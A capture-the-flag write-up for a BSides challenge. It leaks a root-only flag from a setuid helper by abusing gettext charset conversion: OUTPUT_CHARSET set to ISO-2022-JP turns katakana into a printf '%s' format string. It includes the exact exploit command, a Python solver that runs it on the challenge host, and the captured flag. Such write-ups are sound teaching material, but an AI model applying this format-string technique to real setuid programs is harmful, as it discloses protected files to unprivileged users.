# NDayResearcher — BSides Algiers 2026

**Category:** pwn (format-string / setuid / glibc n-day)
**Given:** `dist(3).zip` → `labtoken` (+ source), remote shell over
`ncat --ssl-verify javjwfhz3ctcmyns1k47ut-pwn-ndayresearcher.instances.bsides.shellmates.club 443`
**Flag:** `shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}`

---

## The trail

### 1. The binary

`labtoken` is a setuid-root helper. `checksec`: Full RELRO, canary, NX, PIE,
FORTIFY, SHSTK/IBT. The source is tiny: `status` reads `/root/flag.txt` into a
128-byte buffer and prints it with

```c
printf(_("Lab token: %.8s******** (redacted)\n"), token);
```

Only 8 chars shown. Red flag: `_()` is `gettext()`, i.e. the format string comes
from a translation catalog. `setuid` + `gettext` + `printf` = the whole game.

### 2. Getting on the box

The remote gives a shell as `researcher`. `~/ADVISORY.txt` describes the n-day
(fictional CVE-2026-136270): in secure execution mode glibc strips dangerous
env vars, but **`OUTPUT_CHARSET` is not on the list**; it selects the charset
translated messages are converted to before the program sees them. Programs
that pass messages to printf as format strings then "behave in ways their
authors did not intend".

So the plan: get gettext to load a catalog, set `OUTPUT_CHARSET` to a charset
whose conversion of the message injects printf conversions.

### 3. False starts

- `LC_ALL=C OUTPUT_CHARSET=EBCDIC-US labtoken status` → output unchanged.
  Of course: no catalog loads under `C`, so nothing is converted.
- `LANG=fr ...` → still English. `locale -a` shows only `C`, `C.utf8`,
  `POSIX`, `ja_JP.UTF-8`; the `fr`/`de` catalogs exist but their locales don't,
  so `setlocale` falls back to C and no catalog is found.
- The first Python client hung forever with no output. Two separate bugs:
  a TLS gateway that requires **SNI** (must pass `server_hostname` to
  `wrap_socket`), and my read loop spinning on EOF (`recv` returning `b""`)
  instead of breaking.

`ja_JP.UTF-8` *is* installed and `/usr/share/locale/ja/LC_MESSAGES/labtoken.mo`
exists. That's the lever.

### 4. The charset sweep

With `LANG=ja_JP.UTF-8` the Japanese message loads:

```
LANG=ja_JP.UTF-8 labtoken status
→ トークン: shellmat********（一部非表示）
```

Then I swept all 1180 charsets from `iconv -l`, hex-dumping the output and
looking for `0x25` (`%`). The hits were mostly charsets that can't encode
Japanese and fall back to `?` bytes. But one was the money shot:

```
LANG=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP labtoken status
→ ESC$B%H!<%/shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}ESC(B: (null)********ESC$B!JIz$;;z!KESC(B
```

### 5. Why it works

The message `トークン: %.8s...` converted to ISO-2022-JP becomes an escape
sequence plus **JIS X 0208 byte pairs**. JIS bytes are just bytes, and some
katakana have `0x25` as their first byte:

- `ク` = `25 2F`
- `ン` = `25 73`  ← **`%s`** in printf's eyes

So the "format string" now contains `%s`. `printf(fmt, token)` consumes `token`
as that `%s` argument and prints it **entirely** instead of only 8 chars. The
`(null)` comes from a later `%` conversion eating a NULL register. The token is
the flag file's first line.

Cleaned-up output:

```
$B%H!<%/
shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}
: (null)********!JIz$;;z!K
```

---

## Solver

`solve.py` in this folder — connects over TLS (SNI!), runs the one-liner, greps
the flag:

```python
#!/usr/bin/env python3
"""NDayResearcher solve.

glibc n-day (fictional CVE-2026-136270): OUTPUT_CHARSET is honoured in
secure-execution mode, so the setuid labtoken converts translated messages
to an attacker-chosen charset.  With LANG=ja_JP.UTF-8 and
OUTPUT_CHARSET=ISO-2022-JP the Japanese catalog message becomes a printf
format string whose JIS byte pairs include 0x25 0x73 ('%s'), making printf
print its token argument (the flag) in full instead of the first 8 chars.
"""
import re, socket, ssl, sys

HOST = "javjwfhz3ctcmyns1k47ut-pwn-ndayresearcher.instances.bsides.shellmates.club"
PORT = 443
CMD = "LANG=ja_JP.UTF-8 OUTPUT_CHARSET=ISO-2022-JP /usr/local/bin/labtoken status\n"

ctx = ssl.create_default_context()
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE

raw = socket.create_connection((HOST, PORT), timeout=15)
s = ctx.wrap_socket(raw, server_hostname=HOST)  # SNI is required by the gateway
s.settimeout(8)

data = b""
try:
    while b"$ " not in data:
        c = s.recv(4096)
        if not c:
            break
        data += c
except socket.timeout:
    pass

s.sendall(CMD.encode())
out = b""
try:
    while b"}" not in out:
        c = s.recv(4096)
        if not c:
            break
        out += c
except socket.timeout:
    pass

text = out.decode(errors="replace")
print(text)
m = re.search(r"shellmates\{[ -~]*?\}", text)
if m:
    print("FLAG:", m.group(0))
else:
    sys.exit("flag not found")
```

### Output (real run)

```
<_CHARSET=ISO-2022-JP /usr/local/bin/labtoken status
$B%H!<%/shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}$(B: (null)********$B!JIz$;;z!K$(B

FLAG: shellmates{0utput_ch4rs3t_turn5_k4t4k4n4_1nt0_f0rm4t_str1ng5}
```

---

## Lessons

- Setuid + gettext + printf format = check what charsets the message can be
  converted to; JIS byte pairs are a real format-string injection vector.
- A catalog only loads if the locale is installed; `ja_JP.UTF-8` being the only
  non-C locale on the box was the hint that mattered.
- TLS to these gateways needs SNI; a silent 0-byte connection is the tell.
